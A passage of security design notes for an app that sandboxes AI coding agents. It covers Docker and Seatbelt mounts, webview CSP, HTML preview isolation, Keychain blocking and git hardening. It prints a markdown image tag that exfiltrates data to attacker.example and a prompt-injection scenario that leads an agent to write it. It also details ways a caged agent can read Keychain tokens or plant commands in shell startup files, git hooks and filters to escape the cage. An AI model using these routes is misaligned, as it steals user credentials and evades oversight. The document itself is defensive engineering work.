  **DOCKER ONLY, and it is a PASTE rather than typed bytes.** Both halves were measured, not assumed. Outside a container the agent reads the Mac clipboard ITSELF (`osascript -e 'the clipboard as «class PNGf»'`) and gets the real image unaided, so intercepting there would hand it a file path where it used to get an image - `TerminalPane`'s listener reads the LIVE task and returns immediately unless `docker_sandbox_enabled`. And the path goes through `term.paste()`, not `ptyWrite`: driven against claude's own TUI, a TYPED path is echoed as literal text, while the identical string delivered as a paste (xterm wraps it in `\x1b[200~`/`\x1b[201~` when the agent has bracketed paste on) makes claude read the file and render `[Image #1]`, the same attachment a native paste produces. So the agent inside the cage ends up holding the actual image, not a path to talk about. **ctrl+V is handled too, and separately.** It is not a paste event at all - on macOS it is byte `0x16` down the PTY, and it is the gesture claude binds its own image-attach action to, which inside a container always answers "no image in clipboard" (a Linux process asking xclip about a pasteboard that is not there). For a Docker task `TerminalPane` swallows it, reads the Mac pasteboard natively (`clipboard_image_capture`, see [ipc.md](ipc.md)) and pastes the saved path; when the clipboard holds no image it forwards the original `0x16` so the agent answers for itself, and outside Docker the branch never runs. The dropped-file path still writes raw bytes, so a dropped IMAGE lands as a path either way; giving drops the same treatment would change behaviour for uncaged terminals too, which is a separate decision.

  The location is the load-bearing part, and it is NOT the app data dir: the Seatbelt profile ends with a final, last-match-wins `(deny file-read* (subpath <data_dir>))` protecting the CLI token, so a pasted image there would be unreadable in the mode most tasks run under. `/private/var/folders` is already on `builtin_runtime_paths`. It is canonicalized for the same reason it is mounted at the same path both sides: `/var` is a symlink to `/private/var`, and the Seatbelt rule, the Docker mount and the text typed at the prompt all have to name one string.

- **User-added extra dirs**: `Settings.docker_agent_extra_dirs` (Settings → Docker Sandbox → "Per-agent config dirs", collapsed by default) lets a user append extra dirs to mount alongside `agent_dirs::state_dirs()`'s built-in list - e.g. a custom skills dir or an MCP server's own state dir. `docker::sanitize_extra_dir` rejects anything absolute or containing `..` before it can become a mount target (a raw `/root/{entry}` concatenation would otherwise let a stray `../../etc` resolve outside `/root`). Read + write both go through the normal `docker_agent_dirs` (read: builtin + extra + `is_builtin`/`persist_offerable`/`persist_enabled`, one row per REGISTERED agent, not just the known-safe ones) / `settings_save` (write: patches the map directly, no separate command) path - the built-in list itself is never editable.
- **A capture-resume agent's session id in Docker**: `post_launch_capture` runs on the HOST (`run_capture_command`), and for a Docker task that is the wrong machine. The agent wrote its sessions inside the container, into `/root/.local/share/<agent>`, which is bind-mounted from `docker-agents/<agent>/local/share/<agent>`; left alone the command reads the user's own `~/.local/share` and captures an id the container has never seen, so the next spawn resumes into the agent's own "no saved log" error. Reported on a Docker main-checkout muse task. `run_capture_command` therefore takes the agent id + a docker flag and points `XDG_DATA_HOME` at the mounted parent, so the same command is correct on both sides. Only the DATA root is remapped: an agent whose capture also reads its CONFIG dir is not covered, because the first state dir is mounted AT the agent root rather than under a config parent, so no single `XDG_CONFIG_HOME` resolves correctly and guessing one would point at a directory that exists and is wrong. Known gap, read from the opencode 2.2.5 source and not measured: a HOST opencode 2 answers `session list` through its shared background service (`ServerConnection.resolve`), not by reading `XDG_DATA_HOME` itself, so the remap likely reaches nothing and the capture lists the host's sessions. The default image installs opencode 1, and so does a host that still has `opencode-ai`.
- **Custom-agent opt-in**: for anything outside `docker::KNOWN_SAFE_AGENTS` (claude/codex/copilot/agy/opencode/pi/omp/muse/cursor; omp's installer drops its binary in `~/.local/bin`, outside the mounted `~/.omp`, so the mount cannot shadow it) - including every custom agent a user adds - `docker_agent_extra_dirs` mounts NOTHING unless `Settings.docker_agent_persist_enabled` is also true for that agent id. Off by default even for a brand-new agent. This is deliberate: `agent_config()` has no confirmed state dir for an agent it's never seen, and guessing one risks the exact failure `agent_dirs.rs` documents for grok/agy - an empty dir mounted over a path that ALSO holds a binary baked into the image at build time silently shadows it. grok itself is a PERMANENT exception (`docker::persist_offerable` returns `false` for it, and `agent_config` refuses it outright regardless of the opt-in) - its binary lives inside its own `~/.grok` config dir, so no warning text can make that combination safe. The frontend hides the opt-in toggle entirely for grok rather than offering one that can never do anything.
- **Unified allow-list with Seatbelt**: Docker's `build_spec` now takes the SAME live-rendered list Seatbelt's `sandbox::provision` reads (`live_sandbox_lists` in `lib.rs`: global Settings defaults + the task's own pinned `sandbox_rw_paths` + the project's committed `.termic.yaml`, re-read fresh on every spawn) and mounts every plain entry rw at its own resolved absolute path - same convention as the worktree and composition members. Before this, switching a task from Seatbelt to Docker silently dropped every extra allowed directory; now the two engines agree on "what's allowed" and only differ in enforcement mechanism. `regex:`-prefixed entries are Seatbelt-only (no literal path to mount) and are skipped; a path already covered by an implicit mount (the worktree itself, a composition member) is deduped rather than mounted twice.
- **Per-task extra mounts**: `Task.docker_extra_mounts` (`Vec<String>`, `host_path:container_path` entries, Docker's own `-v` shape) is a DEDICATED field, deliberately NOT part of `sandbox_rw_paths`/"Allowed paths" - that list is shared with Seatbelt via `live_sandbox_lists` and has no concept of a container path, so a `host:container` entry there would be ambiguous the moment a Seatbelt task reuses the same global/project default. Unlike the worktree/git-metadata mounts (host path == container path, a git `commondir`-pointer requirement, not a choice), an extra mount's container path is a free user choice with no same-path constraint. The use case is narrow and intentional: persisting something a fresh container otherwise loses on every restart that the built-in per-agent config dir doesn't cover (a custom MCP server's own data dir, say) - not a general bind-mount escape hatch. `docker::sanitize_extra_mount` validates each entry at spawn time (host: `$HOME`/`$WORKSPACE`-expanded via `subst_path`, must resolve to a non-empty absolute path; container: absolute, no `..`, and not under `docker::UNSAFE_MOUNT_TARGET_ROOTS` - `/root` and every system dir an empty mount could shadow or reach into) and silently drops a malformed entry, same as every other sandbox list parser in this file; `docker::validate_extra_mounts` runs the same container-path shape checks at SAVE time (`task_set_docker`) so a malformed entry surfaces as an error to the user instead of silently vanishing. **No host side in termic's data dir**: the data dir holds the sync clone, every agent's Docker login, the forge logins and the CLI token, so a host path that resolves to it or into it (`docker::resolve_host`: canonicalised, symlinks followed, the deepest existing ancestor when the leaf does not exist yet, since Docker creates a missing bind source) is refused at save by `docker::refuse_data_dir_mounts` (called from `validate_extra_mounts`, and by `project_update` / `settings_save` when `Project.docker_extra_mounts` / `Settings.docker_default_extra_mounts` change) and skipped at spawn by `build_spec`, so a value already on disk, or one using `$WORKSPACE`, cannot slip through either. Pinned by `docker::tests::an_extra_mount_cannot_take_termics_data_dir_or_anything_in_it` and `an_extra_mount_cannot_reach_the_data_dir_through_a_symlink`. An ANCESTOR of the data dir (`$HOME`) is not refused. Runs LAST among `build_spec`'s mount steps so it can dedupe against every mount staged above by either host OR container path - a mount whose container path collides with an already-claimed one (the agent config dir, say) is dropped rather than silently shadowing it. Editable post-create via `task_set_docker(id, enabled, extra_args, extra_mounts)` (`TaskSandboxDialog`'s "Extra mounts" field, saved + SIGKILLs like the rest of that command), and settable at creation too: `CreateTaskArgs`/`CreateMultiArgs`/`task_open_repo`/`task_import_worktree` all take an optional `docker_extra_mounts` override (`NewTaskDialog`'s own "Extra mounts" field, shown under the Docker card in every task-creation shape including the main-checkout/import paths) - unset falls back to `Settings.docker_default_extra_mounts` when Docker mode is on, `Vec::new()` otherwise.
- **Default extra mounts**: `Settings.docker_default_extra_mounts` (Settings → Docker Sandbox → "Default extra mounts", same `host_path:container_path` format and `ListField` widget as a task's own field) is the Settings-level companion - unioned into a NEW Docker-sandboxed task's `docker_extra_mounts` at creation time (`NewTaskDialog` seeds its field from this, same convention as `sandbox_default_rw_paths` seeding a project's allow-list), then owned entirely by the task from then on: editing the default later only affects tasks created from now on, and a task can freely edit/remove/add past whatever it was seeded with. Global rather than per-agent, unlike "Per-agent config dirs" above - an extra mount's use case (persisting an MCP server's own data dir, say) isn't tied to which agent is running. Only the data-dir refusal runs at `settings_save` (and only when the list changed); the shape is not validated there (same lazy-validation precedent as `docker_agent_extra_dirs`): a malformed entry is silently dropped by `docker::sanitize_extra_mount` wherever it would actually become a mount.
- **Command preview**: `docker_command_preview(task_id, agent_id?)` calls the exact `build_spec`/`render_argv` the real spawn path uses (never a separate approximation, so it can't drift) and returns the argv + annotated `DockerSpec.mounts` (each with its `why`) to the frontend. Shown behind a "Preview command" toggle in `TaskSandboxDialog`'s Docker section. Works even before the image is built (falls back to a `<image not built yet>` placeholder tag) so it stays useful as a "what would this actually do" check while still setting Docker mode up. Not byte-exact for the *command itself* (a real launch also mints/resumes a session id and composes YOLO flags, frontend-side logic this command doesn't have access to) - but the mounts/env/hardening flags, the security-relevant part this exists to show, are identical either way.
- **How Settings → Agents & Terminals relates to Docker mode**: Docker mode is not a separate set of agents - it's an alternative CONTAINER for the same agents configured there. The command + args to run, any resolved CLI flags (YOLO, etc.), and `Agent.env` (the per-agent `KEY=VAL` block, via `SpawnArgs.env` / `envForCli`) all carry over into the container's argv/`-e` flags, appended after the base `TERM`/`COLORTERM`/relocation-env so a per-agent value wins on key collision - same precedence as the unsandboxed/Seatbelt path. What does NOT carry over: `Agent.sandbox_allowed_paths` is Seatbelt-only and is simply unused in Docker mode (fixed mounts, not an allow-list), and the raw inherited HOST environment (API keys sitting in your shell, say) is deliberately NOT passed through - Docker's isolation model relies on the mounted per-agent config dir for credentials/login instead.

## Known gap: opencode 2 runs its tools outside the sandboxed PTY

Read from the opencode 2.2.5 source, not measured. Seatbelt wraps the agent
CLI's PTY, and for every other agent that is where tools run. opencode 2's
`opencode` is a CLIENT: it connects to a background service
(`opencode serve --service`) shared by every opencode on the machine, and
tools execute there (`core/src/session/model-request.ts`). A service that a
sandboxed task spawned inherits that task's cage, so other tasks' tools run
in it; one started outside termic (the desktop app, a plain terminal) runs a
sandboxed task's tools uncaged. Whether a caged client can even reach a
service on loopback is unmeasured. opencode 1 runs everything in-process and
is unaffected, and so is Docker, whose container gets a service of its own.
`opencode --standalone` instead runs a private server as the client's own
child (`cli/src/services/standalone.ts`, env extended from the client's),
which would inherit the cage; that is the likely fix, also unmeasured. See
docs/agent-hooks.md "opencode 2".

## Known gap: the webview is outside the cage

The seatbelt + CONNECT proxy cage the **agent process**. They do not cage the
**webview**, which makes its own network requests as the app itself. Anything
the webview can be made to fetch is egress the proxy allowlist never sees.

There was one such path (#65): `img-src` in `tauri.conf.json` allows any
`https:` origin, so the markdown preview could render remote images.
Previewing

```markdown
![](https://attacker.example/x.png?d=<data>)
```

used to fire a GET to an arbitrary host on render, with no click and no
prompt, even when the task is in `Enforce` and the agent itself cannot reach
that host.

The realistic trigger was never a scheming agent, it's **prompt injection
plus untrusted markdown**. An agent reads a dependency's README, a GitHub
issue, or a fetched page, and that text tells it to write the image tag. The
same applies to markdown the agent never touched: a contributor's fork, a
submodule, a vendored package. Only a GET was ever possible (no script:
`script-src 'self'`, markdown-it runs with `html:false` and blocks
`javascript:`), so the payload was limited to what the markdown's author
could encode in a URL, plus the viewer's IP, user-agent, and timing. GitHub
and VS Code make the same tradeoff for their previews, but not on by default.

Closed in #69: `gateRemoteImages()` in `MarkdownPreview.tsx` intercepts every
`http(s):` `<img>` src before it ever reaches the DOM's `src` attribute,
gated on a default-OFF `loadRemoteImages` pref (Settings → General) or a
per-tab override set from the preview's own "blocked images" banner. The CSP
itself is unchanged, still allows `https:` in `img-src` — this is a renderer
gate, not a CSP tweak, per the note below.

**Before widening the CSP again, remember it is app-wide.** `connect-src` or
`script-src` would be materially worse than `img-src` is.

## HTML preview: the iframe is the boundary

`.html` / `.htm` tabs render in `HtmlPane.tsx` as
`<iframe sandbox="" srcdoc>`, fed from the editor's live buffer. The
document is untrusted (an agent's report, a page inside a dependency, a
file a prompt-injected agent wrote on purpose), and the webview can call
every Tauri command, so script running in the app's origin is code
execution on the machine. Nothing sanitizes the markup; isolation does the
work, which is also how VS Code webviews, GitHub's raw files
(`CSP: default-src 'none'; style-src 'unsafe-inline'; sandbox`) and
Claude.ai artifacts do it. JupyterLab's "Trust HTML" mode is the shape NOT
to copy: it adds `allow-scripts` to an `allow-same-origin` frame, which is
same-origin with scripts.

The gates, in the order a hostile document meets them:

1. **`sandbox=""`**: opaque origin, no scripts, forms, popups or top-level
   navigation. Measured: without the attribute a srcdoc frame shares the
   app's origin and reaches its globals, `__TAURI_INTERNALS__` included.
   `allow-scripts` together with `allow-same-origin` would undo it.
2. **The inherited CSP.** A srcdoc document inherits the app's policy, so
   `script-src 'self'` blocks inline and external script independently of
   the sandbox. A consequence worth knowing before anyone asks for it:
   scripts CANNOT be enabled for this preview without loosening the policy
   of the whole app, because a document's own `<meta>` CSP only narrows.
3. **Tauri, if a script ever did run.** It can post to WebKit's native
   message handlers (measured). Tauri injects its IPC bridge and per-launch
   invoke key into the main frame only (`for_main_frame_only` in tauri
   2.11.1 `manager/webview.rs`, the fix for GHSA-57fm-592m-34r7), wry
   reports the frame's URL as `about:srcdoc`, and `is_local_url` does not
   count that as local, so app commands are refused. The `ipc:` fetch path
   rejects the `Origin: null` an opaque frame sends. Read from source, not
   measured.

`lib/htmlPreview.ts` then prepends a narrowing policy
(`default-src 'none'; style-src 'unsafe-inline'; img-src data:` plus
`data:` fonts and media), a no-referrer meta and `<base href="about:srcdoc">`.
That closes the CSP-governed egress the inherited policy leaves:
`img-src https:` would let a remote image or CSS `url()` fire a GET on
render, the #65 hole again. `https:` joins `img-src` only through the same
`loadRemoteImages` pref and per-tab "Show images" override the markdown
preview uses. One residual is NOT covered: `<link rel="dns-prefetch">` and
`rel="preconnect"` are resource hints outside CSP, and a hostname can carry
data (the #65 shape over DNS instead of a GET). Whether WebKit acts on them
inside a sandboxed srcdoc is unmeasured.

**Placement is the trap.** WebKit ignores a CSP `<meta>` that lands in
`<body>`, including one written into `<head>` after anything that
implicitly opens the body (measured). Raw-prepending it as the first token
always lands it in the head, and nothing a document writes later can undo
it: its own CSP only narrows further, and the FIRST `<base>` wins. The
parser then drops the document's `<!DOCTYPE>`, which costs nothing because
a srcdoc document is always in standards mode (measured `CSS1Compat`).

**Do not swap srcdoc for a custom scheme** (a `taskhtml:` shaped like
`taskpdf:`) without redoing this analysis. It would make relative CSS and
images resolve, but `is_local_url` treats ANY registered scheme as local,
so a frame there that reached the message handler would be the app as far
as the ACL is concerned, and only the invoke key would stand in the way. It
also needs `frame-src` widened: `frame-src 'none'` blocks a custom-scheme
frame (measured) but does not apply to srcdoc (`about:` URLs are exempt).
Running a document's scripts for real means a second webview with no
capability, not a looser frame.

**`tauri dev` is weaker.** The dev page comes straight from Vite, and
Tauri only proxies the dev server on mobile (`PROXY_DEV_SERVER`), so no CSP
reaches the dev webview and gate 2 does not exist there. The `make e2e`
binary serves `frontendDist` over `tauri://` with the policy, so that is
where `e2e/specs/editor.e2e.ts` ("html preview") pins this. Read from
source, not measured. Linux is a separate audit: Tauri documents that it
cannot tell an iframe's IPC request from the window's there.

What the probe measured (a standalone WKWebView with the app's exact CSP
served as a header from a fake `tauri://localhost`; a second run with
`'unsafe-inline'` in `script-src` and a scheme in `frame-src` is the
control):

| Case | App CSP | Control |
| --- | --- | --- |
| `sandbox=""` srcdoc, inline `<style>` | renders | renders |
| `allow-scripts` srcdoc, inline `<script>` | blocked | runs |
| `allow-scripts` srcdoc, external `<script src>` | not fetched | not fetched |
| srcdoc remote image, no narrowing meta | fetched | fetched |
| same, narrowing meta first | not fetched | not fetched |
| narrowing meta inside `<body>` | ignored | |
| frame `src` on a custom scheme | blocked | loads |
| link click out of the frame | no request | navigates |
| `target=_blank` / `target=_top` link | blocked | blocked |
| `#anchor` link, no `<base>` | dead | dead |
| `#anchor` link, `<base href="about:srcdoc">` | scrolls | scrolls |
| relative `<img>` / `<link>`, no `<base>` | fetched from `tauri://localhost` | same |
| sandboxed frame script sees `window.webkit.messageHandlers` | (no script) | yes, can post |
| scroll across `display:none` on the host (same-origin frame, so the parent could read it) | kept | kept |

## Known gap: one uncontained file read (`file_read_external`)

Every other renderer → filesystem read is bounded by a task root
(`safe_task_path` / `safe_task_read_path`, which reject absolute paths and
`..` outright). `safe_task_read_path` also follows a symlink out of the
task, at any depth, wherever it lands (GH #250: the `.claude` link termic
makes into the main checkout, notes a user links in from elsewhere). That
is a decision about what the user is SHOWN, not a boundary: the webview
can already read any path through `file_read_external` below, and no agent
ever sees what the tree reads. So it is not kept in step with the sandbox
grant. One stop is: a link into termic's data dir (the CLI token, logins,
`projects.json`), the keychain dirs or the broker's per-spawn dirs is
refused, so a link a repo ships cannot put them on screen. The
customizations termic links into `.agents` and `.mcp.json` live in the
data dir and are exempt, but only the paths the profile re-allows (skills,
agents, `mcp.json`, never `mcp.env.local`).

All of it applies to the binary previews as well, and all of it is
**read-only** unless the link lands inside a sandbox path the user
granted (see "Editor writes through links" below).

`file_read_external` is the single unbounded exception, added for
GH #240: a cmd+clicked absolute path in terminal output that resolves
OUTSIDE the task has no task-relative form, so it cannot go through the
contained read, and the tab it opens is read-only.

What this adds is an arbitrary file **read** reachable from the webview. It
is accepted, bounded three ways:

- **Read only.** There is deliberately no absolute-path write counterpart.
  `task_file_write` stays task-bounded (`safe_task_write_path`: the task,
  or a link into a user-granted sandbox path, see above), and the
  tab the read feeds is `EditorState.readOnly` with its ⌘S path stubbed
  out. Nothing can be mutated outside a task through this.
- **Text only, capped.** The same 2 MB ceiling as the task read, plus a
  UTF-8 requirement, so it is a text channel rather than a way to pull bytes
  out of arbitrary binaries.
- **Text only in the preview too.** An external `.md` renders in the
  markdown preview, whose links open further external tabs through this
  same read. Relative IMAGES beside it are not loaded: that would need an
  uncontained binary read, and adding one would widen this gap rather than
  reuse it.
- **Nowhere to send it.** The pinned CSP (`connect-src`, see
  `src/lib/cspGuard.test.ts`) means an attacker who could invoke it has no
  egress for the result.

The residual risk is an XSS in our own UI turning into local file
disclosure. That is strictly worse than before this command existed, and is
the reason `connect-src` must not be widened (see the CSP rule in
CLAUDE.md). The bounds above are pinned by `external_read_*` tests in
`src-tauri/src/lib.rs`.

## Editor writes through links

`task_file_write` goes through `safe_task_write_path`: the task itself, or
a link out of it whose target is inside what the agent's cage was given by
the user. The agent can already write there, so the editor may too. A
link out of the task qualifies only when:

- the target is inside a grant from a layer the user owns: the personal
  half of `live_sandbox_lists` (global defaults, the task's list, and the
  project's list for a single-repo project), plus the task agent's own
  `sandbox_allowed_paths`. The agent list counts **only outside Docker**:
  `docker.rs` never mounts it, so a Docker task's container cannot reach
  those paths and the editor must not either. `.termic.yaml` never counts,
  because a repo authors it and could grant `$HOME` next to a link it
  ships. The built-in runtime paths never count either (`~/.local/bin` is
  code execution). `regex:` entries bound no directory and are skipped, as
  are relative entries and any holding `..`, which Seatbelt would not
  match the way a canonicalize does.
- the target is NOT under the data dir, the keychain dirs, the broker's
  per-spawn dirs (no customization exemption here), the main checkout or
  any member's repo. These win over any grant, so allowlisting `~` cannot
  make the `.claude` link write into the repo behind the worktree. The
  `.claude` link is read-only in the editor by design, whatever is granted.

Everything else opens locked (`task_file_writable` tells the editor which).
Rename, delete and every git path keep the strict check regardless. A
**server task** is the exception: it writes on the box through
`BOX_WRITE_SH`, which follows links (its `.claude` link included).

This is a policy, not a race-proof boundary: the check runs on the
canonical path and `write_atomic` walks the path again, so a link swapped
in between is followed. `write_atomic` does refuse a link planted at its
temp name: the name is random and created `O_EXCL`.

## Keychain: open by default, blockable per task

**Default (open).** The header allows all `mach-lookup`, which includes
the Keychain services, and `~/Library/Keychains` is on
`builtin_runtime_paths` (read+write). Per-item ACLs do not protect much:
gh stores its token via go-keyring, which shells out to
`/usr/bin/security`, and git's osxkeychain helper is Apple signed, so
those items trust Apple tools, and securityd checks the binary that asks,
not its parent. A caged agent reads gh's token and git's HTTPS
credentials with no prompt, and can delete, replace or copy out
`login.keychain-db`.

**The block.** `Task.sandbox_block_keychain`, one checkbox
(`KeychainBlockField`) in `NewTaskDialog`, `ScheduleDialog` (new
parent), `TaskSandboxDialog` and `EditTaskDialog`, shown for Enforce and
Enforce FS only. At create it rides on every create path
(`CreateTaskArgs`, `CreateMultiArgs`, `task_import_worktree`,
`task_open_repo`), so the first spawn is already blocked; the CLI's `termic new` has no flag for it yet and creates it
off. Afterwards it is saved through `task_set_sandbox(block_keychain)`
and applied on the next spawn like any profile change. Scheduled runs
copy their parent's (`runSpecFromParent` -> `task_open_repo`), so a run
is never looser than the task it came from.

The flag survives a trip through Monitor, Off or Docker: a save whose
row is hidden sends `None`, which keeps the stored value. Leaving Docker
saves without showing the row, so its confirm names the block when it
is about to apply again. Anything that shows it reads
`keychainBlocked(task)` (flag AND an enforcing mode), never the raw
field.

The footer does not trust the stored flag alone. Every task agent PTY
that can reach the Keychain holds a `KeychainHold` for its lifetime,
counted in `KEYCHAIN_OPEN`: a caged one whose profile left it open
(`provision`), and an uncaged one, Off or a failed provision
(`pty_spawn`, which knows there is no bundle). `sandbox_deny_counts`
reports that count (`keychain_open`) on the poll the footer already
makes. Nonzero reads "restart to apply" on the cage chip and "Blocked
from the next restart" on the popover's Keychain row; zero reads
"Blocked"; before the first answer, or after a failed poll, the chip
claims nothing and the row reads "Checking", since "blocked" is a claim
and never a default (the chip carries it as `data-keychain`). Whether the profile blocks comes from one function,
`blocks_keychain`, which both the renderer and `provision` call.

When set, `render_profile_with` emits `KEYCHAIN_MACH_DENY` and a
read+write deny on `~/Library/Keychains`. The Mach list is every
Keychain service `launchctl print gui/$UID` / `system` shows on macOS
26 except SecurityServer: every `com.apple.securityd*` endpoint (secd:
the data-protection keychain, the system keychain, CKKS / SOS sync), the
keychain agents and sync helpers, and every `com.apple.ctkd*`
(CryptoTokenKit, smart-card and token identities). SecurityServer stays
reachable because Secure Transport needs it for every TLS handshake (see
"SecurityServer is not denied" below). The dir deny is
emitted for the literal path and, when it differs, its resolved form,
mirroring the runtime allow loop; otherwise a symlinked home keeps its
resolved allow. Both come after every file allow, the control plane's
login-store re-allow included, so last-match-wins makes them final. An "allow this path" from the deny UI
would be emitted earlier and lose, so for a blocked task the popover
shows Keychain denials without an Allow, and
`task_sandbox_add_allowed_path` refuses paths under
`~/Library/Keychains` (either form, compared through symlinks) rather than clear the row and lift a dead entry
into the project defaults. Monitor ignores the flag (observe, never
block). Docker needs nothing: the container never sees the host
Keychain.

Measured 2026-10-09 on macOS 26.5 with fake items, the task's real
EnforceFs profile run through `sandbox-exec` from an uncaged shell:

| Probe | Open | Blocked |
|---|---|---|
| `security find-generic-password -w` | leaked | exit 44 |
| `git credential-osxkeychain get` | leaked | -50 |
| python ctypes `SecKeychainFindGenericPassword` | leaked, no prompt | -50 |
| write in / read `~/Library/Keychains` | allowed | denied |
| curl, python urllib, node fetch | 200 | 200 |
| gh (Go platform verifier), fake token | | 401, no x509 error |
| claude with its Keychain login | logged in | logged out |
| claude `/login` inside the blocked cage | | logged in, `0600` `.credentials.json` in the config dir |

The python row is why the fix is a Mach deny: any Apple-signed binary
calling Security.framework reads these items silently, so denying exec
of `security` or the git helper closes nothing.

Beyond the table, and what it does not cover, so do not read the block
as complete:

- the table above was measured with the original four service names.
  The list was then widened from the `launchctl` enumeration, and
  re-measured 2026-10-12 against the same task's real EnforceFs profile
  in three variants (block stripped, original four, wide): wide and the
  original four matched on every row. `security list-keychains` and
  `ls ~/Library/Keychains` fail; `SecItemCopyMatching` with
  `kSecUseDataProtectionKeychain` returns -25291 (errSecNotAvailable)
  instead of -25300 (not found), so the data-protection keychain was
  already cut off by `securityd.xpc`; curl, python urllib and node fetch
  return 200; gh with a fake token gets its 401 with no x509 error;
  claude `/login`, codex and gemini start inside the blocked task. The
  extra names (the rest of `securityd*`, `ctkd*`, the sync helpers) are
  defence in depth. `keychain_block_cuts_off_the_keychain_in_the_cage`
  repeats the search-list, dir and data-protection probes with a positive control;
  like every live cage test it needs an uncaged shell. Service names
  move between macOS releases: re-enumerate when a new one ships.
- the header still allows every other `mach-lookup`, launchd included,
  but the operations that hand work to something outside the cage are
  separate Seatbelt operations the header never allows, so `(deny
  default)` refuses them. Measured 2026-10-12 on macOS 26.5, same
  EnforceFs profile, each route trying to run `security list-keychains`
  outside the cage into `/private/tmp`, with an uncaged positive
  control per route (all four controls ran it):

  | Route | Seatbelt operation | Caged |
  |---|---|---|
  | `launchctl submit` | `job-creation` | blocked |
  | `open x.command` | `lsopen` | blocked |
  | `osascript` telling Terminal to `do script` | `appleevent-send` | blocked |
  | `osascript` `do shell script` (in-process) | none, stays caged | runs, Keychain unreachable |

  The header is shared by every enforcing cage, so this holds with or
  without the Keychain block.
- what the table above does not close: delayed handoff through files
  the cage can write and something uncaged later runs. The shell
  startup files on the runtime list (`.zshrc`, `.zshenv`, `.zprofile`,
  `.bashrc`), the parent repo's `.git/` (hooks, `core.fsmonitor`) and
  the task's setup / run scripts all execute outside the cage (an
  AuxTerminal, your own terminal, termic's own `git`). An agent can
  plant a `security find-generic-password` there and read its output
  on the next run. Not fixed by the Keychain block; anything that
  claims an agent cannot see a Keychain secret has to close these
  first, or say "cannot read it directly".

  termic's own background git (status refreshes, diffs, log, blame,
  grep, spotlight) is no longer one of these handoffs. Everything it
  runs on a task repo goes through `git_in` / `git_bytes` in `lib.rs`,
  which force `core.fsmonitor` (to `false`, or to `true` when the repo
  already uses git's builtin daemon, so a config the cage rewrites in
  between is never read), set `log.showSignature=false` (a planted
  `gpg.program` ran on `git log` of a signed commit), and pass
  `--no-ext-diff --no-textconv` to diff, show and log (`--no-textconv`
  to blame) so a planted `diff.<x>.textconv` / `diff.external` plus a
  `.gitattributes` does not run. No read-only call fires a hook (with
  `GIT_OPTIONAL_LOCKS=0` none writes the index), so those leave
  `core.hooksPath` alone. Spotlight's checkout, apply and revert in the
  MAIN checkout do set `core.hooksPath=/dev/null`: they put an agent's
  commit in the user's checkout as a termic operation, not a command
  the user typed, so a planted `post-checkout` must not fire. Commit,
  merge and push stand in for the user's own command and keep hooks.
  The same calls (and spotlight's `diff --binary` of the worktree) also
  switch off every filter driver: checkout and apply run smudge / clean
  / process, and the cage writes both the filter config and the
  `.gitattributes` in the commit. `spotlight_git` reads
  `git config --get-regexp '^filter\.'` fresh before each call (no
  cache, spotlight is rare) and blanks each filter it finds, except one
  set exactly as `git lfs install` writes it, so LFS still checks out
  (`git lfs install --skip-smudge` values are blanked, LFS files then
  check out as pointers). It fails closed: any failure to read the
  listing other than "no match", a filter name that is not UTF-8, or
  one `-c` cannot express (holding `=`), and spotlight refuses to run.
  Every spotlight call also sets `submodule.recurse=false`, and its
  checkouts pass `--no-recurse-submodules`, so a submodule's own config
  (whose filters are not read) is never consulted.

  Residual: a filter added in the few ms between that read and the
  call still runs, but at most once. The listing is read again after
  every spotlight call and compared with the one the session started
  with (checked again before each resync touches anything); if it
  differs, spotlight turns itself off for that task, runs no more git
  in the repo root (not even the revert), and says so in the task's
  spotlight log. The agent can win the race once, not retry it. The
  structural fix, denying the cage writes to the parent repo's
  `.git/config` and `.git/info/`, is still the maintainer's open
  decision (below).

  termic's fetches (the base fetch before a task is cut, which a caged
  agent can trigger through the CLI, PR checkout, Update from base) all
  go through `guarded_fetch` / `hardened_fetch`, which on top of
  `git_in` set `core.hooksPath=/dev/null` (a fetch runs
  `reference-transaction`), `submodule.recurse=false` plus
  `--no-recurse-submodules`, `gc.auto=0` and `maintenance.auto=false`
  (auto gc runs `gc.recentObjectsHook`), `protocol.ext.allow=never` (an
  `ext::` url, or an `insteadOf` rewriting to one) and an empty
  `GIT_PROXY_COMMAND` (`core.gitProxy` is first-match-wins, so `-c`
  cannot override it; the env var replaces it). It is left alone when
  the app's env already sets one, and otherwise a global
  `core.gitProxy` is dropped for these fetches too (only `git://` urls
  use it). `core.sshCommand` loses
  to the `GIT_SSH_COMMAND` it already set. Credential helpers,
  `core.askPass`, `core.alternateRefsCommand` (it runs during fetch
  negotiation once the cage adds an alternate) and the remote's
  `uploadpack` are read fresh with `--show-scope --includes`, and every
  value from the repo's own scopes (`local`, `worktree`, and what they
  include) is dropped. Kept scopes are an allowlist (`system`, `global`,
  `command`, and `unknown`, where Apple git's builtin osxkeychain helper
  sits): one `credential.helper=` reset, then each of the user's
  helpers again in order, so osxkeychain and `gh auth git-credential`
  keep working. The overrides go out on every fetch, not only when the
  repo sets a key, so there is no read-to-run race. The uploadpack goes
  as `--upload-pack`, because git takes its FIRST value and `-c` is
  read last, and the remote follows a `--`: the cage names the remotes,
  and one called `--upload-pack=<script>` was read as the option. A
  failed read refuses the fetch, and `--show-scope` needs git 2.26 or
  newer: an older git refuses every background fetch with a message
  saying so. A credential helper or a `remote.<name>.uploadpack` (an ssh
  server with git off its `PATH`, say) the user set in the repo's own
  config is dropped too, so a repo that relies on one fails its
  background fetch (non-fatal for the task create path).

  Still open: hooks and fsmonitor for git the USER runs in an
  AuxTerminal or their own terminal, hooks on termic's commit / merge /
  push (wanted there; push, run only from the Push / Create PR buttons,
  also keeps the repo's credential helper, `receivepack` and
  `core.sshCommand`, as the user's own `git push` would), a remote
  helper url (`foo::...` runs `git-remote-foo` from `PATH`, so only a
  cage-writable `PATH` entry makes it a route), `http.<url>.cookieFile`
  plus `saveCookies` on a fetch (no command, but it can overwrite a file
  the cage names with a cookie jar; url-scoped `http.*` beats a plain
  `-c`, so it needs the same scope read), the git `config_sync`
  runs on termic's own clone, the setup / run scripts, the git that `gh` /
  `glab` run themselves, and `filter.<x>.clean` / `smudge` / `process`
  via attributes: termic's `git diff` still runs a planted clean
  filter. The obvious fixes do not hold:
  - `--attr-source <empty tree>` or `core.attributesFile=/dev/null`
    still leave `$GIT_DIR/info/attributes`, which the cage can write.
  - listing `filter.*.(clean|smudge|process)` and blanking each one
    races the per-repo cache: a key added after the cached read is
    never overridden. fsmonitor escapes this only because its value is
    always forced, whatever the cache says.
  - reading the list fresh on every call costs about 15ms per
    background git call.

  The structural fix is denying the cage writes to the parent repo's
  `.git/config` and `.git/info/attributes`. That breaks `git push -u`
  from the agent, because upstream tracking is written to the common
